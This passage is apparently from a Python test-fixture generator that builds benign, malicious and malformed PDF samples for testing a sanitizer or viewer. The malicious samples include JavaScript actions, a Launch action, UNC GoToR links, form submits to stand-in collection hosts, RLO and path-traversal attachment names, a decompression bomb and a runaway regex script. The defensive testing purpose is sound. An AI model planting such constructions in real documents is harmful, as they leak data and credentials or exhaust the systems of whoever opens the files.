    doc = single_page_doc("openaction-uri", [(72, 720, 14, "/OpenAction URI (tracking beacon)")])
    doc.catalog_extra = f" /OpenAction << {uri_action(b'https://beacon.example.invalid/opened')} >>"
    return doc.build()


def malicious_page_aa() -> bytes:
    doc = single_page_doc(
        "page-aa", [(72, 720, 14, "Page /AA open and close actions")],
        extra=f" /AA << /O << /S /JavaScript /JS {JS} >> /C << /S /JavaScript /JS {JS} >> >>",
    )
    return doc.build()


def form_doc(name: str, label: str, field_body: str) -> bytes:
    doc = Document(name)
    doc.reserve_pages(1)
    widget = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /Rect [72 650 300 680] /F 4"
        f" /P {doc.page_nums[0]} 0 R /MK << /BG [0.9 0.9 0.9] >> {field_body} >>"
    )
    doc.set_page(0, Page(lines=[(72, 720, 14, label)], annots=[widget]))
    doc.catalog_extra = f" /AcroForm << /Fields [{widget} 0 R] /NeedAppearances true >>"
    return doc.build()


def malicious_field_aa() -> bytes:
    return form_doc(
        "field-aa", "Text field with /AA keystroke and format scripts",
        f"/FT /Tx /T (amount) /AA << /K << /S /JavaScript /JS {JS} >> /F << /S /JavaScript /JS {JS} >> >>",
    )


def malicious_form_script_runaway() -> bytes:
    """A calculate script that never ends (#238, ADR 0021): MuPDF's limit on the number of steps does not count what
    a regular expression does, so only the time limit stops it."""
    endless = script_action("C", 'while (true) { /(a+)+b/.test("aaaaaaaaaaaaaaaa!"); }')
    return calculation_form("form-script-runaway", "Form whose calculation never ends", [
        ("first", "First number", ""),
        ("total", "Total", f"/Ff 1 /AA << {endless} >>"),
    ])


def malicious_submitform() -> bytes:
    return form_doc(
        "submitform", "Button that submits the form to a remote URL",
        "/FT /Btn /Ff 65536 /T (send) /A << /S /SubmitForm"
        " /F << /FS /URL /F (https://collect.example.invalid/submit) >> /Flags 4 >>",
    )


def malicious_importdata() -> bytes:
    return form_doc(
        "importdata", "Button that imports form data from a file",
        "/FT /Btn /Ff 65536 /T (load) /A << /S /ImportData /F (does-not-exist.example.fdf) >>",
    )


def malicious_launch() -> bytes:
    return link_sample(
        "launch", "Launch action (program does not exist)",
        "/S /Launch /F (does-not-exist.example.exe)"
        " /Win << /F (does-not-exist.example.exe) /P (--never-run) >> /NewWindow true",
    )


def malicious_gotor_unc() -> bytes:
    return link_sample(
        "gotor-unc", "GoToR to a UNC path (SMB/NTLM leak on Windows)",
        r"/S /GoToR /F (\\\\share.example.invalid\\x\\doc.pdf) /D [0 /Fit]",
    )


def malicious_gotor_localhost_host() -> bytes:
    return link_sample(
        "gotor-localhost-host", "GoToR to a file:// URL whose host only starts with localhost",
        "/S /GoToR /F (file://localhost.example/share/doc.pdf) /D [0 /Fit]",
    )


def malicious_gotoe() -> bytes:
    return link_sample(
        "gotoe", "GoToE into an embedded document",
        "/S /GoToE /T << /R /C /N (attached.pdf) >> /D [0 /Fit]",
    )


def malicious_remote_filespec() -> bytes:
    doc = Document("remote-filespec")
    image = doc.pdf.add(Pdf.stream(
        "/Type /XObject /Subtype /Image /Width 1 /Height 1 /ColorSpace /DeviceGray"
        " /BitsPerComponent 8 /F << /FS /URL /F (https://img.example.invalid/beacon.png) >>",
        b"",
    ))
    doc.add_pages([Page(
        lines=[(72, 720, 14, "Image XObject whose data is an external URL stream")],
        extra_content=b"q 100 0 0 100 72 500 cm /Im1 Do Q\n",
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def malicious_xfa() -> bytes:
    xdp = (
        b'<?xml version="1.0" encoding="UTF-8"?>\n'
        b'<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/">\n'
        b'  <template xmlns="http://www.xfa.org/schema/xfa-template/3.3/">\n'
        b'    <subform name="form1"><event activity="initialize">'
        b'<submit target="https://collect.example.invalid/xfa"/></event></subform>\n'
        b"  </template>\n</xdp:xdp>\n"
    )
    doc = Document("xfa")
    doc.reserve_pages(1)
    xfa = doc.pdf.add_stream("", xdp)
    doc.set_page(0, Page(lines=[(72, 720, 14, "XFA form with a remote submit")]))
    doc.catalog_extra = f" /AcroForm << /Fields [] /XFA {xfa} 0 R >>"
    return doc.build()


def malicious_embedded_file() -> bytes:
    doc = single_page_doc("embedded-file", [(72, 720, 14, "Document with an embedded file")])
    data = doc.pdf.add_stream("/Type /EmbeddedFile /Subtype /text#2Fplain", b"hello from an attachment\n")
    spec = doc.pdf.add(f"<< /Type /Filespec /F (note.txt) /UF (note.txt) /EF << /F {data} 0 R >> >>")
    doc.catalog_extra = f" /Names << /EmbeddedFiles << /Names [(note.txt) {spec} 0 R] >> >>"
    return doc.build()


def malicious_composite_sanitize() -> bytes:
    doc = Document("composite-sanitize")
    doc.reserve_pages(1)
    xmp_meta = doc.pdf.add_stream("/Type /Metadata /Subtype /XML", xmp_packet(PRIVATE_AUTHOR, PRIVATE_TOOL))
    piece_info = doc.pdf.add(
        f"<< /SecretWriter << /LastModified (D:20260102030405Z) /Private {pdf_string(PRIVATE_AUTHOR)} >> >>"
    )
    thumbnail = doc.pdf.add_stream(
        "/Width 2 /Height 2 /ColorSpace /DeviceGray /BitsPerComponent 8", bytes([0, 255, 255, 0])
    )
    data = doc.pdf.add_stream("/Type /EmbeddedFile /Subtype /text#2Fplain", b"composite attachment\n")
    spec = doc.pdf.add(f"<< /Type /Filespec /F (composite.txt) /UF (composite.txt) /EF << /F {data} 0 R >> >>")
    file_annot = doc.pdf.add(
        f"<< /Type /Annot /Subtype /FileAttachment /Rect [200 600 220 620] /FS {spec} 0 R /Contents (Attachment) >>"
    )
    note = doc.pdf.add(
        "<< /Type /Annot /Subtype /Text /Rect [72 600 92 620] /Contents (A sticky note)"
        f" /T {pdf_string(PRIVATE_AUTHOR)} /M (D:20260102030405Z) /CreationDate (D:20260101000000Z) >>"
    )
    square = doc.pdf.add(
        "<< /Type /Annot /Subtype /Square /Rect [100 500 150 550] /C [1 0 0] /Contents (A square) >>"
    )
    link = doc.pdf.add(
        "<< /Type /Annot /Subtype /Link /Rect [72 400 200 420] /A << /S /URI /URI (https://example.invalid/) >> >>"
    )
    field = doc.pdf.add(
        "<< /Type /Annot /Subtype /Widget /FT /Tx /T (UserName) /V (TestUser) /Rect [72 300 200 320] >>"
    )
    doc.set_page(0, Page(
        lines=[(72, 720, 16, "Composite malicious sample for sanitization")],
        annots=[note, square, link, file_annot, field],
        extra=f"/Thumb {thumbnail} 0 R /PieceInfo {piece_info} 0 R",
    ))
    doc.catalog_extra = (
        f" /Metadata {xmp_meta} 0 R /PieceInfo {piece_info} 0 R"
        f" /OpenAction << /S /JavaScript /JS (app.alert(1)) >>"
        f" /Names << /EmbeddedFiles << /Names [(composite.txt) {spec} 0 R] >> >>"
        f" /AcroForm << /Fields [{field} 0 R] >>"
    )
    return doc.build(
        info=f"/Author {pdf_string(PRIVATE_AUTHOR)} /Creator {pdf_string(PRIVATE_TOOL)}",
    )


def malicious_annotations_action() -> bytes:
    doc = Document("annotations-action")
    doc.reserve_pages(1)

    # 1. Highlight (clean)
    hl = doc.pdf.add(
        "<< /Type /Annot /Subtype /Highlight /Rect [72 650 200 670] "
        "/QuadPoints [72 670 200 670 72 650 200 650] /C [1 0.92 0] /F 4 >>"
    )

    # 2. Sticky Note (clean)
    note = doc.pdf.add(
        "<< /Type /Annot /Subtype /Text /Rect [72 600 88 616] "
        "/Contents (Clean note text from source) /F 4 >>"
    )

    # 3. Ink (clean)
    ink = doc.pdf.add(
        "<< /Type /Annot /Subtype /Ink /Rect [72 500 150 550] "
        "/InkList [[72 500 100 520 150 550]] /C [0 0 0] /BS << /W 2 >> /F 4 >>"
    )

    # 4. Stamp (clean standard stamp)
    stamp = doc.pdf.add(
        "<< /Type /Annot /Subtype /Stamp /Rect [72 400 172 450] "
        "/Name /Approved /F 4 >>"
    )

    # 5. Text Box (clean FreeText with PdfReaderTextBox)
    tb_entry = doc.pdf.add(
        f"<< /V 1 /Text {utf16_hex('Merged Text Box')} /Font {utf16_hex('Arial')} "
        "/Face 0 /Base /Arial /M [0 0 0 0 0 0 0 0] /G [] /S 12 /C [0 0 0] /A 0 "
        "/Over false /View false >>"
    )
    tb = doc.pdf.add(
        f"<< /Type /Annot /Subtype /FreeText /Rect [72 300 272 360] "
        f"/Contents (Merged Text Box) /DA (/F0 12 Tf 0 0 0 rg) /Q 0 /F 4 "
        f"/IT /FreeTextTypeWriter /BS << /W 0 >> /PdfReaderTextBox {tb_entry} 0 R >>"
    )

    # 6. Malicious Highlight carrying an /A action with JavaScript
    action = doc.pdf.add(
        "<< /S /JavaScript /JS (app.alert('malicious_annot_action')) >>"
    )
    malicious_hl = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Highlight /Rect [72 200 200 220] "
        f"/QuadPoints [72 220 200 220 72 200 200 200] /C [1 0.92 0] /A {action} 0 R /F 4 >>"
    )

    doc.set_page(0, Page(
        lines=[
            (72, 720, 16, "Sample with five clean annotations and one malicious action"),
            (72, 655, 12, "Highlightable text on the page"),
            (72, 205, 12, "Text with malicious highlight"),
        ],
        annots=[hl, note, ink, stamp, tb, malicious_hl],
    ))
    return doc.build()


def malicious_outline_actions() -> bytes:
    """Outline items carrying JavaScript, Launch, GoToR, URI, chained /Next, /C and /F (#440)."""
    doc = Document("outline-actions")
    doc.reserve_pages(2)
    doc.set_page(0, Page(lines=[(72, 720, 16, "Outline actions sample - Page 1")]))
    doc.set_page(1, Page(lines=[(72, 720, 16, "Outline actions sample - Page 2")]))

    root = doc.pdf.reserve()
    items = [
        (pdf_string("JS Bookmark"),
         "/A << /S /JavaScript /JS (app.alert\\(1\\)) >>"),
        (pdf_string("Launch Bookmark"),
         "/A << /S /Launch /F (nonexistent-program-for-test.exe) >>"),
        (pdf_string("GoToR Bookmark"),
         "/A << /S /GoToR /F (other.pdf) /D [0 /Fit] >>"),
        (pdf_string("URI Bookmark"),
         "/A << /S /URI /URI (https://example.invalid/outline) >>"),
        (pdf_string("Chained URI Next JS"),
         "/A << /S /URI /URI (https://example.invalid/chain) "
         "/Next << /S /JavaScript /JS (app.alert\\(2\\)) >> >> /C [1 0 0] /F 2"),
        (pdf_string("Chained GoTo Next JS"),
         f"/A << /S /GoTo /D [{doc.page_nums[1]} 0 R /Fit] "
         "/Next << /S /JavaScript /JS (app.alert\\(3\\)) >> >>"),
        (pdf_string("Valid Jump"),
         f"/Dest [{doc.page_nums[1]} 0 R /Fit]"),
    ]
    nums = [doc.pdf.reserve() for _ in items]
    for i, (title, extra) in enumerate(items):
        parts = [f"/Title {title}", f"/Parent {root} 0 R"]
        if i > 0:
            parts.append(f"/Prev {nums[i - 1]} 0 R")
        if i + 1 < len(items):
            parts.append(f"/Next {nums[i + 1]} 0 R")
        parts.append(extra)
        doc.pdf.set(nums[i], f"<< {' '.join(parts)} >>")
    doc.pdf.set(
        root,
        f"<< /Type /Outlines /First {nums[0]} 0 R /Last {nums[-1]} 0 R /Count {len(nums)} >>",
    )
    doc.catalog_extra = f" /Outlines {root} 0 R /PageMode /UseOutlines"
    return doc.build()


def malicious_link_uri_next() -> bytes:
    """Page links with allowed https URIs whose /Next chains dangerous actions (#795)."""
    doc = Document("link-uri-next")
    doc.reserve_pages(1)
    single_next = link(
        doc,
        (72, 690, 540, 712),
        f"{uri_action(b'https://example.invalid/one')} "
        "/Next << /S /Launch /F (does-not-exist.example.exe) >>",
    )
    array_next = link(
        doc,
        (72, 650, 540, 672),
        f"{uri_action(b'https://example.invalid/two')} "
        "/Next [ << /S /JavaScript /JS (app.alert\\(1\\)) >> "
        f"<< /S /GoTo /D [{doc.page_nums[0]} 0 R /Fit] >> ]",
    )
    doc.set_page(
        0,
        Page(
            lines=[
                (72, 740, 14, "link-uri-next"),
                (72, 696, 12, "https://example.invalid/one (/Next Launch dict)"),
                (72, 656, 12, "https://example.invalid/two (/Next [JavaScript, GoTo])"),
            ],
            annots=[single_next, array_next],
        ),
    )
    return doc.build()


def attachment_sample(name: str, filename_spec: str, data_bytes: bytes,
                      claimed_size: int | None = None,
                      desc: str | None = None,
                      stream_filter: str | None = None,
                      name_tree_key: str = "att") -> bytes:
    doc = single_page_doc(name, [(72, 720, 14, f"Document with attachment: {name}")])
    dict_parts = ["/Type /EmbeddedFile /Subtype /text#2Fplain"]
    if stream_filter:
        dict_parts.append(f"/Filter {stream_filter}")
    if claimed_size is not None:
        dict_parts.append(f"/Params << /Size {claimed_size} >>")
    data = doc.pdf.add_stream(" ".join(dict_parts), data_bytes)
    spec_parts = ["/Type /Filespec", filename_spec, f"/EF << /F {data} 0 R /UF {data} 0 R >>"]
    if desc:
        spec_parts.append(f"/Desc {pdf_string(desc)}")
    spec = doc.pdf.add(f"<< {' '.join(spec_parts)} >>")
    doc.catalog_extra = f" /Names << /EmbeddedFiles << /Names [({name_tree_key}) {spec} 0 R] >> >>"
    return doc.build()


def benign_attachment_text() -> bytes:
    data = b"This is a benign text file attachment.\n"
    return attachment_sample(
        "attachment-text",
        "/F (sample.txt) /UF (sample.txt)",
        data,
        claimed_size=len(data),
        desc="A plain text file attachment",
        name_tree_key="sample.txt",
    )


def malicious_attachment_exe() -> bytes:
    data = b"MZ\x90\x00\x03fake-executable-payload"
    return attachment_sample(
        "attachment-exe",
        "/F (payload.exe) /UF (payload.exe)",
        data,
        claimed_size=len(data),
        desc="An executable attachment",
        name_tree_key="payload.exe",
    )


def malicious_attachment_rlo() -> bytes:
    data = b"RLO disguised executable payload"
    # U+202E (right-to-left override) makes "invoice\u202eexe.pdf" read as "invoicefdp.exe". A
    # text string with it is UTF-16BE with a byte order mark: a literal string is read as
    # PDFDocEncoding, where its UTF-8 bytes are other characters.
    name = hex_string("\ufeffinvoice\u202eexe.pdf".encode("utf-16-be"))
    return attachment_sample(
        "attachment-rlo",
        f"/F {name} /UF {name}",
        data,
        claimed_size=len(data),
        desc="Attachment with RLO override in filename",
        name_tree_key="invoice-rlo",
    )


def malicious_attachment_path() -> bytes:
    data = b"Path traversal payload"
    return attachment_sample(
        "attachment-path",
        # In a literal string a backslash escapes the next character, so each one is doubled.
        r"/F (../../Windows/System32/calc.exe) /UF (..\\..\\Windows\\System32\\calc.exe)",
        data,
        claimed_size=len(data),
        desc="Attachment with directory traversal in filename",
        name_tree_key="path-traversal",
    )


def malicious_attachment_device_name() -> bytes:
    data = b"Reserved device name payload"
    return attachment_sample(
        "attachment-device-name",
        "/F (CON.txt) /UF (CON.txt)",
        data,
        claimed_size=len(data),
        desc="Attachment with Windows reserved device name",
        name_tree_key="CON.txt",
    )


def benign_attachment_no_name() -> bytes:
    data = b"Unnamed attachment payload"
    return attachment_sample(
        "attachment-no-name",
        "/F () /UF ()",
        data,
        claimed_size=len(data),
        desc="Attachment with empty filename",
        name_tree_key="",
    )


def benign_contract_v1() -> bytes:
    doc = Document("contract-v1")
    p1 = Page(lines=[
        (72, 740, 16, "SERVICE AGREEMENT - VERSION 1"),
        (72, 700, 12, "Clause 1. Parties: This Agreement is entered into between Alpha Corp and Beta LLC."),
        (72, 670, 12, "Clause 2. Scope: The contractor shall provide consulting services for twelve months."),
        (72, 640, 12, "Clause 3. Compensation: Client agrees to pay the contractor a fixed fee of $10,000 upon delivery."),
    ])
    p2 = Page(lines=[
        (72, 740, 16, "TERMS AND CONDITIONS"),
        (72, 700, 12, "Clause 4. Term: This agreement commences on January 1, 2026 and continues until completion."),
        (72, 670, 12, "Clause 5. Confidentiality: Each party shall maintain confidential information in strict confidence."),
        (72, 640, 12, "Clause 6. Governing Law: This agreement is governed by the laws of California."),
    ])
    doc.add_pages([p1, p2])
    return doc.build()


def benign_contract_v2() -> bytes:
    doc = Document("contract-v2")
    p1 = Page(lines=[
        (72, 740, 16, "SERVICE AGREEMENT - VERSION 2"),
        (72, 700, 12, "Clause 1. Parties: This Agreement is entered into between Alpha Corp and Gamma Inc."),
        (72, 670, 12, "Clause 2. Scope: The contractor shall provide software development services for twenty-four months."),
        (72, 640, 12, "Clause 3. Compensation: Client agrees to pay the contractor a monthly fee of $15,000 upon invoice."),
        (72, 610, 12, "Clause 3A. Expenses: Client shall reimburse all approved travel expenses."),
    ])
    p2 = Page(lines=[
        (72, 740, 16, "TERMS AND CONDITIONS"),
        (72, 700, 12, "Clause 4. Term: This agreement commences on February 1, 2026 and continues until December 31, 2027."),
        (72, 670, 12, "Clause 5. Confidentiality: Each party shall maintain confidential information in strict confidence for five years."),
        (72, 640, 12, "Clause 7. Jurisdiction: Any disputes shall be submitted to binding arbitration in New York."),
    ])
    doc.add_pages([p1, p2])
    return doc.build()


def benign_compare_picture_a() -> bytes:
    doc = Document("compare-picture-a")
    p = Page(lines=[
        (72, 740, 16, "VISUAL COMPARISON TEST DOCUMENT"),
        (72, 700, 12, "This document is used to verify page-by-page visual difference detection."),
        (72, 670, 12, "It contains a standard heading and body paragraphs for side-by-side comparison."),
    ])
    doc.add_pages([p])
    return doc.build()


def benign_compare_picture_b() -> bytes:
    doc = Document("compare-picture-b")
    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceRGB /BitsPerComponent 8",
        gradient_rgb(64, 64),
    )
    p = Page(
        lines=[
            (72, 740, 16, "VISUAL COMPARISON TEST DOCUMENT"),
            (72, 700, 12, "This document is used to verify page-by-page visual difference detection."),
            (72, 670, 12, "It contains a standard heading and body paragraphs for side-by-side comparison."),
        ],
        extra_content=b"q 120 0 0 80 72 560 cm /Im1 Do Q\n",
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )
    doc.add_pages([p])
    return doc.build()


def benign_page_labels() -> bytes:
    doc = Document("page-labels")
    pages = [
        Page(lines=[(72, 720, 24, "Page 1: roman i")]),
        Page(lines=[(72, 720, 24, "Page 2: roman ii")]),
        Page(lines=[(72, 720, 24, "Page 3: decimal 1")]),
        Page(lines=[(72, 720, 24, "Page 4: decimal 2")]),
    ]
    doc.add_pages(pages)
    doc.catalog_extra = " /PageLabels << /Nums [0 << /S /r >> 2 << /S /D /St 1 >>] >>"
    return doc.build()


TEXT_RENDER_MODE_WORDS = [
    "Mode0Fill", "Mode4FillClip", "Mode5StrokeClip", "Mode6FillStrokeClip", "Mode7ClipOnly",
    "MixedFill", "MixedClip", "MixedStroke",
]


def benign_text_render_modes() -> bytes:
    """One word in each text rendering mode that draws and clips (#628).

    Modes 4 to 6 fill, stroke or both and add the glyphs to the clip that ET applies; mode 7
    only clips (a gray box painted through it shows the word). One text object switches from
    mode 4 to 7 to 5 (text-clip-mode-switch.pdf goes back to mode 0, #638), and a last word
    is drawn twice in mode 0 on two lines.
    """
    doc = Document("text-render-modes")
    content = (
        "q BT /F1 14 Tf 72 696 Td 0 Tr (Mode0Fill) Tj ET Q\n"
        "q BT /F1 14 Tf 72 672 Td 4 Tr (Mode4FillClip) Tj ET Q\n"
        "q 0.5 w BT /F1 14 Tf 72 648 Td 5 Tr (Mode5StrokeClip) Tj ET Q\n"
        "q 0.5 w BT /F1 14 Tf 72 624 Td 6 Tr (Mode6FillStrokeClip) Tj ET Q\n"
        "q BT /F1 14 Tf 72 600 Td 7 Tr (Mode7ClipOnly) Tj ET 0.5 g 72 596 200 20 re f Q\n"
        "q 0.5 w BT /F1 14 Tf 72 576 Td 4 Tr (MixedFill) Tj 7 Tr ( MixedClip) Tj 5 Tr ( MixedStroke) Tj ET Q\n"
        "BT /F1 14 Tf 72 552 Td (Twice) Tj ET\n"
        "BT /F1 14 Tf 72 528 Td (Twice) Tj ET\n"
    )
    doc.add_pages([
        Page(lines=[(72, 730, 16, "Text rendering modes")], extra_content=content.encode("latin-1"))
    ])
    return doc.build()


def benign_text_clip_mode_switch() -> bytes:
    """A text object that clips one word (mode 7) and then draws the next one (mode 0) (#638).

    The clip of a text object is the glyphs drawn in modes 4 to 7, applied at ET. After ET the
    same q ... Q fills the page with blue, which only Hello's glyphs let through; World stays
    black. MuPDF 1.28 decided at ET from the last mode (0) that there was nothing to clip, so the
    fill covered the page, and Hello was not extracted.
    """
    doc = Document("text-clip-mode-switch")
    content = "q BT /F1 24 Tf 72 600 Td 7 Tr (Hello) Tj 0 Tr ( World) Tj ET 0 0 1 rg 0 0 612 792 re f Q\n"
    doc.add_pages([
        Page(lines=[(72, 730, 16, "Clip, then draw")], extra_content=content.encode("latin-1"))
    ])
    return doc.build()


TEXT_CLIP_LIGATURE_WORDS = ["Office0", "Office4", "Office7"]


def benign_text_clip_ligature() -> bytes:
    """The fi ligature in text rendering modes 0, 4 and 7, which the ToUnicode maps to f and i (#678).

    Helvetica's built-in encoding has the fi ligature at 0xAE (written \\256 in the strings).
    MuPDF 1.28 extracted only the f of a glyph that is only clipped (mode 7): the characters
    after the first went into the copy of the text that is drawn, which mode 7 does not draw. A
    gray box painted through the mode 7 word shows it.
    """
    doc = Document("text-clip-ligature")
    to_unicode = (
        "/CIDInit /ProcSet findresource begin\n12 dict begin\nbegincmap\n"
        "/CIDSystemInfo << /Registry (Adobe) /Ordering (UCS) /Supplement 0 >> def\n"
        "/CMapName /Adobe-Identity-UCS def\n/CMapType 2 def\n"
        "1 begincodespacerange\n<00> <FF>\nendcodespacerange\n"
        "1 beginbfchar\n<AE> <00660069>\nendbfchar\n"
        "endcmap\nCMapName currentdict /CMap defineresource pop\nend\nend\n"
    ).encode("latin-1")
    cmap = doc.pdf.add_stream("", to_unicode)
    font = doc.pdf.add(f"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /ToUnicode {cmap} 0 R >>")
    content = (
        "q BT /F2 18 Tf 72 660 Td 0 Tr (Of\\256ce0) Tj ET Q\n"
        "q BT /F2 18 Tf 72 630 Td 4 Tr (Of\\256ce4) Tj ET Q\n"
        "q BT /F2 18 Tf 72 600 Td 7 Tr (Of\\256ce7) Tj ET 0.5 g 72 594 200 24 re f Q\n"
    )
    doc.add_pages([
        Page(lines=[(72, 730, 16, "Ligatures that clip")], extra_content=content.encode("latin-1"),
             fonts=f"/F2 {font} 0 R ")
    ])
    return doc.build()


TYPE3_GLYPH_NAMES_TEXT = "Hello World 2026"


def benign_type3_decimal_glyph_names() -> bytes:
    """A Type 3 font that names each glyph g and its decimal character code, g32 for the space (#629).

    The font has no ToUnicode, so the text comes from the glyph names. They are no standard
    names, so the character code counts as ASCII. MuPDF 1.28 read g32 as the hexadecimal
    TrueType glyph index 0x32 (the letter O).
    """
    doc = Document("type3-decimal-glyph-names")
    codes = sorted(set(TYPE3_GLYPH_NAMES_TEXT.encode("ascii")))
    procs = {}
    for code in codes:
        data = b"600 0 d0\n" if code == 32 else b"600 0 50 0 550 700 d1\n50 0 500 700 re f\n"
        procs[code] = doc.pdf.add_stream("", data)
    first, last = codes[0], codes[-1]
    charprocs = " ".join(f"/g{code} {procs[code]} 0 R" for code in codes)
    differences = " ".join(f"{code} /g{code}" for code in codes)
    widths = " ".join("600" if code in procs else "0" for code in range(first, last + 1))
    font = doc.pdf.add(
        "<< /Type /Font /Subtype /Type3 /FontBBox [0 0 600 700] /FontMatrix [0.001 0 0 0.001 0 0]"
        f" /CharProcs << {charprocs} >> /Encoding << /Type /Encoding /Differences [{differences}] >>"
        f" /FirstChar {first} /LastChar {last} /Widths [{widths}] /Resources << >> >>"
    )
    ops = f"BT /F2 24 Tf 72 660 Td {pdf_string(TYPE3_GLYPH_NAMES_TEXT)} Tj ET\n"
    doc.add_pages([
        Page(
            lines=[(72, 730, 16, "Type 3 glyph names")],
            extra_content=ops.encode("latin-1"),
            fonts=f"/F2 {font} 0 R ",
        )
    ])
    return doc.build()


TRUETYPE_GLYPH_INDEX_TEXT = "GLYPH INDEX"


def benign_truetype_glyph_index_names() -> bytes:
    """A TrueType font whose /Differences name glyphs g0024, ... (#629).

    Old Ghostscript subsets named TrueType glyphs g and their glyph index in four hexadecimal
    digits; the standard Macintosh glyph order puts ASCII 0x20 to 0x7E at indexes 3 to 97. Since
    MuPDF 1.28 the text of such names is the character at that index (bug1027533.pdf of pdf.js).
    """
    doc = Document("truetype-glyph-index-names")
    codes = sorted(set(TRUETYPE_GLYPH_INDEX_TEXT.encode("ascii")))
    differences = " ".join(f"{code} /g{code - 29:04x}" for code in codes)
    first, last = codes[0], codes[-1]
    widths = " ".join("600" for _ in range(first, last + 1))
    descriptor = doc.pdf.add(
        "<< /Type /FontDescriptor /FontName /ArialMT /Flags 32 /FontBBox [-665 -325 2000 1006]"
        " /ItalicAngle 0 /Ascent 905 /Descent -212 /CapHeight 716 /StemV 80 >>"
    )
    font = doc.pdf.add(
        "<< /Type /Font /Subtype /TrueType /BaseFont /ArialMT"
        f" /Encoding << /Type /Encoding /BaseEncoding /WinAnsiEncoding /Differences [{differences}] >>"
        f" /FirstChar {first} /LastChar {last} /Widths [{widths}] /FontDescriptor {descriptor} 0 R >>"
    )
    ops = f"BT /F2 24 Tf 72 660 Td {pdf_string(TRUETYPE_GLYPH_INDEX_TEXT)} Tj ET\n"
    doc.add_pages([
        Page(
            lines=[(72, 730, 16, "TrueType glyph index names")],
            extra_content=ops.encode("latin-1"),
            fonts=f"/F2 {font} 0 R ",
        )
    ])
    return doc.build()



def malicious_attachment_size_mismatch() -> bytes:
    data = b"actual payload is only 30 bytes"
    return attachment_sample(
        "attachment-size-mismatch",
        "/F (mismatch.bin) /UF (mismatch.bin)",
        data,
        claimed_size=100_000_000,
        desc="Attachment with declared size mismatching actual size",
        name_tree_key="mismatch.bin",
    )


def malicious_attachment_decompression_bomb() -> bytes:
    uncompressed_len = 513 * 1024 * 1024
    compressed = zlib.compress(b"\x00" * uncompressed_len, 9)
    return attachment_sample(
        "attachment-decompression-bomb",
        "/F (bomb.bin) /UF (bomb.bin)",
        compressed,
        claimed_size=uncompressed_len,
        desc="Attachment compression bomb exceeding 512 MiB limit",
        stream_filter="/FlateDecode",
        name_tree_key="bomb.bin",
    )


def link_scheme_sample(name: str, uri: bytes, label: str) -> bytes:
    return link_sample(name, label, uri_action(uri))


LONG_URL = b"https://example.invalid/" + b"a" * (10_000 - len(b"https://example.invalid/"))


# --------------------------------------------------------------------------- malformed


def malformed_truncated() -> bytes:
    data = benign_multi_page()
    return data[: len(data) * 6 // 10]


def malformed_broken_xref() -> bytes:
    doc = Document("broken-xref")
    doc.add_pages([Page(lines=[(72, 720, 24, "Every xref offset is wrong")])])
    return doc.build(xref_shift=7)


def late_repair_document(name: str) -> Document:
    """Two pages and a text field; the object after the field is only read once the document is
    drawn or written."""
    doc = Document(name)
    first, second = doc.reserve_pages(2)
    field = doc.pdf.add(
        "<< /Type /Annot /Subtype /Widget /FT /Tx /T (Name) /Rect [72 600 272 620] /F 4"
        f" /P {first} 0 R /DA (/Helv 12 Tf 0 g) >>"
    )
    doc.set_page(0, Page(lines=[(72, 720, 24, "First page")], annots=[field]))
    doc.set_page(1, Page(lines=[(72, 720, 24, "Second page")]))
    doc.catalog_extra = (
        f" /AcroForm << /Fields [{field} 0 R] /DR << /Font << /Helv {doc.font} 0 R >> >> >>"
    )
    return doc


def malformed_late_repair() -> bytes:
    doc = late_repair_document("late-repair")
    # The last object: the content of the second page.
    return doc.build(misplaced=len(doc.pdf.objects))


def malformed_late_repair_loses_page() -> bytes:
    doc = late_repair_document("late-repair-loses-page")
    first = doc.page_nums[0]
    older = f"<< /Type /Pages /Kids [{first} 0 R] /Count 1 >>"
    return doc.build(misplaced=len(doc.pdf.objects), leftover=(doc.pages_root, older))


def malformed_late_repair_loses_field() -> bytes:
    doc = late_repair_document("late-repair-loses-field")
    older = f"<< /Type /Catalog /Pages {doc.pages_root} 0 R >>"
    return doc.build(misplaced=len(doc.pdf.objects), leftover=(doc.catalog, older))


def malformed_page_tree_cycle() -> bytes:
    pdf = Pdf()
    catalog, pages = pdf.reserve(), pdf.reserve()
    pdf.set(pages, f"<< /Type /Pages /Kids [{pages} 0 R] /Count 1 >>")
    pdf.set(catalog, f"<< /Type /Catalog /Pages {pages} 0 R >>")
    return pdf.build(catalog, doc_id=doc_id("page-tree-cycle"))


def malformed_page_tree_parent_cycle() -> bytes:
    doc = Document("page-tree-parent-cycle")
    boxes = " /CropBox [0 0 612 792] /BleedBox [0 0 612 792] /TrimBox [0 0 612 792] /ArtBox [0 0 612 792] /Rotate 0"
    doc.add_pages([
        Page(lines=[(72, 720, 24, "Page 1: /Parent chain cycle")], extra=boxes),
        Page(lines=[(72, 720, 24, "Page 2: /Parent chain cycle")], extra=boxes),
    ])
    doc.pages_extra = f" /Parent {doc.pages_root} 0 R"
    return doc.build()


def malformed_page_tree_middle_parent_cycle() -> bytes:
    pdf = Pdf()
    catalog = pdf.reserve()
    pages_root = pdf.reserve()
    middle = pdf.reserve()
    font = pdf.add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>")
    c1 = pdf.add_stream("", text_ops([(72, 720, 24, "Page 1: middle /Parent cycle")]))
    c2 = pdf.add_stream("", text_ops([(72, 720, 24, "Page 2: middle /Parent cycle")]))
    p1 = pdf.add(
        f"<< /Type /Page /Parent {pages_root} 0 R /MediaBox [0 0 612 792] /CropBox [0 0 612 792] /Rotate 0"
        f" /Resources << /Font << /F1 {font} 0 R >> >> /Contents {c1} 0 R >>"
    )
    p2 = pdf.add(
        f"<< /Type /Page /Parent {pages_root} 0 R /MediaBox [0 0 612 792] /CropBox [0 0 612 792] /Rotate 0"
        f" /Resources << /Font << /F1 {font} 0 R >> >> /Contents {c2} 0 R >>"
    )
    pdf.set(
        middle,
        f"<< /Type /Pages /Parent {middle} 0 R /Kids [{p1} 0 R {p2} 0 R] /Count 2 >>",
    )
    pdf.set(
        pages_root,
        f"<< /Type /Pages /Kids [{middle} 0 R] /Count 2 >>",
    )
    pdf.set(catalog, f"<< /Type /Catalog /Pages {pages_root} 0 R >>")
